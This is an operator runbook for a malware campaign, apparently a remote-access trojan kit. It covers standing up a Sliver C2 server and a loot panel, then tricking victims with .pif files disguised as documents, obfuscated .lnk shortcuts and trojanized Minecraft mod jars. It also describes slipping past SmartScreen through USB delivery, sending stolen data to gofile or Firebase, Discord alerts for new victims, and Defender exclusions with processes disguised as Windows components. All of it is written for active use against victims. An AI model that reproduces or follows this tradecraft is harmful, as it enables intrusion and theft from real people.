# RBH â€” Operator Runbook

Everything you actually do. The kit handles the rest.

---

## 1. Fresh VPS (or disaster recovery)

Transfer the kit with scp, then extract and run it:

```
# from your PC (PowerShell / cmd):
scp "C:\Users\procat\Documents\rat stub\rbh-vps-kit.zip" root@<vps-ip>:/opt/

# on the VPS:
cd /opt
python3 -m zipfile -e rbh-vps-kit.zip /opt/rbh-kit      # or: unzip rbh-vps-kit.zip -d /opt/rbh-kit
cd /opt/rbh-kit && sudo bash setup.sh                  # NOT ./setup.sh - zips carry no exec bit
```

Wait for `[+] setup complete`. That's the whole install: packages, toolchain,
nginx + gate, sliver (old implant keys restored), panel, first build, daily
timer. Nothing else to run.

## 2. Going live

| # | action |
|---|---|
| 1 | Open **10013** (pull + panel + loot), **8888** (C2), **31337** (operator client) on the box's firewall |
| 2 | GitHub `vps.txt` â†’ `base=http://<ip>:10013` and `key=` **matching the campaign key** |
| 3 | GitHub `c2.txt` â†’ `<ip>:8888` |
| 4 | Panel â†’ Settings â†’ set **Key** to the same campaign key (and Base URL to the box's) |
| 5 | Panel â†’ Rotate now (or `sudo /opt/rbh-builder/tools/rotate.sh`) so artifacts bake the values |
| 6 | Done â€” everything resolves from GitHub at runtime |

## 3. Daily operator work (panel via SSH tunnel)

The panel is loopback-only on the VPS (`/panel` answers 127.0.0.1 only) — there
is no public website endpoint. Tunnel in first:

```
# PowerShell / cmd on your PC - keep the window open while you use the panel
ssh -N -L 10013:127.0.0.1:10013 root@<vps-ip>

# or in the background (returns immediately):
ssh -f -N -L 10013:127.0.0.1:10013 root@<vps-ip>
```

then open `http://127.0.0.1:10013/panel` locally. Close the tunnel with
Ctrl+C (foreground) or `taskkill /IM ssh.exe` (background). The pull server
and loot upload stay public on `<ip>:10013` for implants.

**One-liner delivery** - Dashboard shows the current daily launch token.
The line is `stage1-run.exe --rbh-run=<token>`. Token rotates daily at
03:17 UTC; yesterday's line is dead. `tools\rbh-run.ps1` reads the live
manifest for you - never type a token from memory.

**Binder delivery** - Binders tab -> upload the decoy file -> Build. The type
(pdf/docx/xlsx/pptx/png/mp4/xml/ppt/exe/scr/jar) and display name are detected
from the file itself (an "advanced" section overrides). Double-clicks are
guarded: a build already running refuses a second one. Each build also
publishes a `.pif` twin of the binder: Explorer always hides that extension
and the association runs the PE, so `Invoice.pdf.pif` reads as
`Invoice.pdf` with no RTLO and no visible target line. Victim double-clicks;
the chain does the rest.

**lnk delivery** - `tools\make_lnk.ps1` cuts a shortcut that pulls the binder
(or stage 1) through the key gate: `.lnk` is always hidden too, `-Obfuscate`
splits the URL across cmd variables, `-Type` copies the matching binder
`.ico` next to it. `tools\make_ps_lnk.ps1` does the same with an encoded
PowerShell payload whose inner fragments rotate on every generation.

**Delivery heads-up (MOTW)** - files downloaded through a browser or mail
client carry Mark-of-the-Web and Windows prompts (SmartScreen or a security
warning) on first run, for every extension tested (exe, com, lnk, pif, vbs,
wsf, bat, cmd, js; hta is unreliable). Files from USB, SMB, or pulled by our
own lnk/curl carry no mark and run silently. Prefer USB delivery of the
`.pif` twin; signing (EV) is the only fix for a marked file.

**Mod-jar delivery** - Binders tab -> type `jar` -> name it like a mod
(`Sodium-0.5.8.jar`). This is a real Fabric mod jar: the victim drops it in
`mods/`, our loader is injected into one of the mod's own classes (no extra
entrypoint, metadata untouched), the bridge sits encrypted inside an existing
asset, and the chain runs from the mod's normal init. Upload a real mod as
decoy and it merges into it (the mod still works; only an existing class and
one asset change, signatures stripped if present). Needs
`default-jdk-headless` on the box (setup.sh installs it).

**Loot** - Loot tab lists every machine by Discord account name (falls back
to hostname, then serial). When gofile offload is on (`GOFILE_TOKEN`), blobs
upload to gofile, leave the VPS disk, and the page shows the download links
plus the folder password (configured, or random and persisted in
`/srv/payload/.gofile_password` - delete it to reroll). Download the `.loot`
from gofile, then use *Decrypt a downloaded blob* in the panel to get the zip
back. Firebase Storage/Firestore work as alternates (`FIREBASE_*`).

**Webhooks** - Dashboard -> Settings: paste a Discord webhook to get alerts
(new hit with machine name, exact Sofia time, IP and session; loot uploads;
stale rotation). Per-kind webhooks override the shared one, "clear webhooks"
removes them all.

**Vault** - long-lived secrets (GitHub PAT, gofile token, Firebase SA, panel
seed password) are encrypted at rest in `config/secrets.env.enc`. The
passphrase never lives on the VPS:
```
bash /opt/rbh-builder/tools/vault.sh unlock   # tmpfs copy for the panel
bash /opt/rbh-builder/tools/vault.sh lock
bash /opt/rbh-builder/tools/vault.sh rekey    # change passphrase
```

**Sessions** - sliver client on your PC points at the operator cfg
(panel -> opcfg), connects to `<ip>:31337`.

**Accounts** - two roles: `admin` sees everything (dashboard, builds,
settings, rotate, users, opcfg); `operator` sees only Binders and Loot.
Manage them on the Users page (admin only). The first admin is seeded from
`PANEL_PASSWORD` in `campaign.conf` on first start; stored hashed in
`config/users.json` (0600).
## 4. Campaign rotation (key or host change)

1. Edit GitHub `vps.txt` (`base=` / `key=`) and/or `c2.txt`.
2. Panel â†’ Settings â†’ set the matching Key/Base URL.
3. Rotate once â€” baked fallbacks, nginx gate and artifacts all move together.

The pull key must **always agree** between GitHub `vps.txt` and the panel's
campaign key, or pulls 403.

## 5. After testing on your own machine (wipe)

Run as admin â€” removes every artifact and restores Defender:

```powershell
Stop-Process -Name RuntimeBrokerHost,Active,SpeechUXHost -Force -EA SilentlyContinue
Unregister-ScheduledTask -TaskName "Runtime Broker" -Confirm:$false -EA SilentlyContinue
Unregister-ScheduledTask -TaskName "Microsoft Speech UX" -Confirm:$false -EA SilentlyContinue
Remove-Item C:\Windows\System32\RuntimeBrokerHost.exe, C:\Windows\System32\RuntimeBrokerHost.dll -Force -EA SilentlyContinue
Remove-Item C:\Windows\SysWOW64\SpeechUXHost.exe -Force -EA SilentlyContinue
Remove-Item C:\Windows\rbh.flag -Force -EA SilentlyContinue
foreach ($h in 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths',
               'HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths') {
    Remove-ItemProperty $h -Name 'C:\' -EA SilentlyContinue }
foreach ($h in 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\UX Configuration',
               'HKLM:\SOFTWARE\Microsoft\Windows Defender\UX Configuration') {
    Remove-ItemProperty $h -Name 'Notification_Suppress' -EA SilentlyContinue }
Remove-Item "$env:LOCALAPPDATA\pnpm\bin\Active.exe" -Force -EA SilentlyContinue
Remove-Item "$env:TEMP\rbhloot" -Recurse -Force -EA SilentlyContinue
```

Then **reboot**. Tamper Protection blocks re-enabling real-time protection
from a session â€” a restart restores it automatically. Verify:
`Get-MpComputerStatus | Select RealTimeProtectionEnabled` â†’ True.

## 6. When something breaks

| symptom | cause | fix |
|---|---|---|
| pulls 403 | GitHub key â‰  panel key | sync them, rotate once |
| no session, pulls 200 | implant can't reach C2 | `c2.txt` points at the right `<ip>:8888` |
| chain dies after stage 1 pull | server serving a stale build | re-sync: `cp /opt/rbh-builder/out/* /srv/payload/<build>/` or rotate |
| loot page empty | panel just restarted mid-name-cache | refresh; names cache once per blob |
| panel down | `systemctl status rbh-panel` | `journalctl -u rbh-panel -n 20` |
| WSL "VPS" unreachable after reboot | WSL IP moved | re-wire the host portproxy to the new `wsl hostname -I` |

## 7. What runs without you

- Daily 03:17 UTC: rebuild, new build id + token, publish, gate re-render,
  48 h build prune, 7 d loot prune. `flock`-guarded, panel-safe.
- Guardian: heartbeat watch (60 s), relaunches the payload, single global
  mutex â€” one instance per machine ever.
- Old implants re-register automatically after any VPS rebuild.

---

Kit zip: `rbh-vps-kit.zip` (~295 MB) â€” one file, any box, back online in one
command. Source: GitHub `procatt182/s-source`. Nothing else to remember.
